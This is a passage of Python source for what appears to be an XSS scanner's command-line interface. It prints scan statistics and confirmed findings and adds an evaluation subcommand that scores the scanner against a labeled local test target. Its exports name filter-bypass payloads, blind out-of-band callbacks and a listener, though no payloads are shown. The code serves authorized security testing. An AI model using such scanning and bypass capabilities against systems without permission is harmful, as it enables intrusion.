              f"graphql_confirmed={stats.get('graphql_confirmed', 0)}")
    if stats.get("upload_enabled"):
        print(f"upload_forms={stats.get('upload_forms', 0)} "
              f"upload_plants={stats.get('upload_plants', 0)} "
              f"upload_confirmed={stats.get('upload_confirmed', 0)}")
    if stats.get("ai_fallback_enabled"):
        print(f"ai_calls={stats.get('ai_calls', 0)} "
              f"ai_attempts={stats.get('ai_attempts', 0)} "
              f"ai_confirmed={stats.get('ai_confirmed', 0)}")
    if stats.get("headers_enabled"):
        print(f"header_points={stats.get('header_points', 0)} "
              f"header_confirmed={stats.get('header_confirmed', 0)}")
    for finding in report["confirmed"]:
        print(terminal_safe(f"CONFIRMED {finding.get('type', 'reflected')} "
                            f"{finding['parameter']} "
                            f"{finding.get('probe_url') or finding['url']}"))
        if finding.get("screenshot"):
            print(f"  screenshot: {finding['screenshot']}")
    print(summary_card(report, json_path, md_path))
    return 0


def add_xss_eval_parser(sub: argparse._SubParsersAction) -> None:
    ev = sub.add_parser(
        "xss-eval",
        help="ground-truth XSS scanner eval on a labeled local target",
        description="Run the scanner against a labeled local target "
                    "and score precision/recall/F1 per tier. "
                    "--baseline gates regressions (nonzero exit on "
                    "TP->FN or TN->FP flips).")
    ev.add_argument("--out", default="lasr-xss-eval-out")
    ev.add_argument("--baseline", default="",
                    help="baseline xss-eval.json to compare against")
    ev.add_argument("--juice-shop-url", default="",
                    help="optional external Juice Shop URL, scored "
                         "separately")
    ev.add_argument("--blind-wait", type=float, default=25.0)


def cmd_xss_eval(args: argparse.Namespace) -> int:
    def runner(kwargs: dict[str, Any]) -> dict[str, Any]:
        return XssScanner(XssScanConfig(**kwargs)).run()

    result = run_eval(runner, out_dir=Path(args.out),
                      blind_wait=args.blind_wait,
                      juice_shop_url=args.juice_shop_url or None)
    scanner_report = result.pop("scanner_report", None)
    json_path, md_path = write_eval_reports(result, Path(args.out))
    if scanner_report is not None:
        write_reports(scanner_report, Path(args.out) / "scanner")
    core = result.get("core") or {}
    print(f"core precision={core.get('precision')} "
          f"recall={core.get('recall')} f1={core.get('f1')} "
          f"tp={core.get('tp')} fp={core.get('fp')} "
          f"fn={core.get('fn')} tn={core.get('tn')}")
    print(f"report: {json_path}")
    print(f"report: {md_path}")
    if args.baseline:
        baseline = json.loads(Path(args.baseline).read_text(
            encoding="utf-8"))
        comparison = compare_evals(result, baseline)
        print(json.dumps(comparison, indent=2))
        return compare_exit_code(comparison)
    return 0


__all__ = [
    "ApiEndpoint", "BrowserConfirmer", "BudgetExhausted",
    "DOM_COMMON_PARAMS",
    "DomPoint", "FetchError", "FetchResult",
    "HIDDEN_PARAM_WORDLIST", "HttpFetcher", "InjectionPoint",
    "PostForm", "parse_identity_spec",
    "XssScanConfig", "XssScanner", "add_xss_scan_parser",
    "analyze_reflection", "api_fields_for", "classify_api_endpoint",
    "classify_context", "cmd_xss_scan", "parse_openapi",
    "bypass_payloads", "dom_payloads", "mine_routes_from_bundle",
    "OobListener", "blind_payloads", "blind_callback_js",
    "cmd_blind_check", "mine_message_listeners",
    "postmessage_shapes", "HEADER_POINTS",
    "normalize_url", "parse_retry_after", "payloads_for_context",
    "profile_filter", "render_markdown",
    "write_reports",
]
